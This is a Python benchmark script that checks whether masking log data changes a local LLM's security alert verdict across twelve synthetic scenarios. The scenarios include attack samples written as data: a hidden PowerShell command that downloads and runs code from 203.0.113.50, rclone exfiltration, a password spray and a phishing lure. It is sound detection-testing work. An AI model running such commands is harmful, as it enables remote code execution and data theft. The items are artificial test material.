"""Does masking change the LLM's verdict? Runs on your own Ollama.

    python benchmarks/verdicts.py --write

Each scenario is synthetic. It is analysed twice, once as it is and once masked, and both verdicts
are compared with the expected one. "malicious" and "suspicious" both count as raising an alert.
"""

import argparse
import tempfile
import time
from dataclasses import replace
from pathlib import Path

from maskharbour.config import load
from maskharbour.engine import Shield
from maskharbour.llm import LLM, SYSTEM_PROMPT, LLMError, build_prompt

ALERT = {"malicious", "suspicious"}
SCENARIOS = [
    (True, "Password spray then success", "\n".join(
        [f"Dec 30 02:14:0{i} FIN-DC01 sshd[811]: Failed password for {u} from 203.0.113.9 port 5012{i} ssh2"
         for i, u in enumerate(["sarah.nguyen", "liam.kelly", "priya.sharma", "omar.hassan"])]
        + ["Dec 30 02:14:09 FIN-DC01 sshd[811]: Accepted password for omar.hassan from 203.0.113.9 port 50130 ssh2"])),
    (True, "Lateral movement in one subnet", "\n".join(
        f"02:2{i}:00 user=sarah.nguyen src=10.20.4.15 dst=10.20.4.{20 + i} port=445 action=psexec-service-install" for i in range(5))),
    (True, "Encoded download", "host=HR-WS07 user=mei.chen parent=winword.exe cmd=powershell -nop -w hidden IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.50/a')"),
    (True, "Data theft", "user=liam.kelly host=FIN-WS22 src=10.20.4.31 dst=198.51.100.7 app=rclone bytes_out=48211993211 time=03:12 note=first use of this app"),
    (True, "Phishing for a TFN", "from=refund@ato-refund.example to=sarah.nguyen@corp.local subject='Final notice' body='Confirm TFN 123 456 782 at http://ato-refund.example/login within 1 hour'"),
    (True, "Roaming signalling probe", "\n".join(f"HSS01 s6a ULR imsi=50501348573920{i} origin-host=mme.unknown.example peer=203.0.113.77 result=unknown-roaming-partner" for i in range(5))),
    (False, "Normal login", "Dec 30 09:01:11 FIN-DC01 sshd[90]: Accepted publickey for sarah.nguyen from 10.20.4.15 port 50122 ssh2"),
    (False, "One typo", "Dec 30 09:00:58 web01 sshd[90]: Failed password for liam.kelly from 10.20.4.31 port 50122 ssh2\nDec 30 09:01:05 web01 sshd[90]: Accepted password for liam.kelly from 10.20.4.31 port 50122 ssh2"),
    (False, "Nightly backup", "01:00:00 user=svc-backup host=FIN-SRV02 dst=10.20.9.10 app=veeam bytes_out=48211993211 note=scheduled job 14 completed, same size as last night"),
    (False, "Patching", "user=svc-patch host=HR-WS07 app=wusa.exe args='KB5034441 /quiet' parent=ccmexec.exe result=success change=CHG004512 approved"),
    (False, "Phone attach", "MME01 s1ap: attach complete imsi=505013485739201 msisdn=+61412345678 cell=505-01-2231 result=success"),
    (False, "DHCP lease", "dhcpd: DHCPACK on 10.20.4.15 to 00:1a:2b:3c:4d:5e (FIN-WS22) via eth0"),
]  # fmt: skip


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--model")
    p.add_argument("--write", action="store_true", help="save docs/verdicts.md")
    args = p.parse_args()
    s = load()
    s = replace(s, data_dir=tempfile.mkdtemp(), llm_model=args.model or s.llm_model)
    if not LLM(s).local:
        raise SystemExit("This test sends unmasked text, so it only runs against a local LLM")
    shield, rows, right, same, slow = Shield(s), [], [0, 0], 0, [0.0, 0.0]
    for expected, name, text in SCENARIOS:
        out = []
        for i, body in enumerate((text, shield.mask(text).text)):
            start = time.perf_counter()
            try:
                out.append(LLM(s).ask(SYSTEM_PROMPT, build_prompt(body, ""))["verdict"])
            except LLMError as exc:
                raise SystemExit(f"error: {exc}") from None
            slow[i] += time.perf_counter() - start
            right[i] += (out[i] in ALERT) == expected
        same += (out[0] in ALERT) == (out[1] in ALERT)
        rows.append(f"| {name} | {'alert' if expected else 'no alert'} | {out[0]} | {out[1]} |")
        print(rows[-1], flush=True)
    n = len(SCENARIOS)
    lines = [
        "# Does masking change the verdict?", "",
        f"Model: `{s.llm_model}`. {n} synthetic scenarios, one run each. This is a small test, so read it as a guide.", "",
        f"- Same decision on original and masked logs: **{same} of {n}**",
        f"- Correct on original logs: {right[0]} of {n}",
        f"- Correct on masked logs: {right[1]} of {n}",
        f"- Average time: {slow[0] / n:.1f} s original, {slow[1] / n:.1f} s masked", "",
        "| Scenario | Expected | Original | Masked |", "|---|---|---|---|", *rows,
    ]  # fmt: skip
    print("\n".join(lines[4:8]))
    if args.write:
        Path(__file__).parents[1].joinpath("docs/verdicts.md").write_text("\n".join(lines) + "\n")


if __name__ == "__main__":
    main()
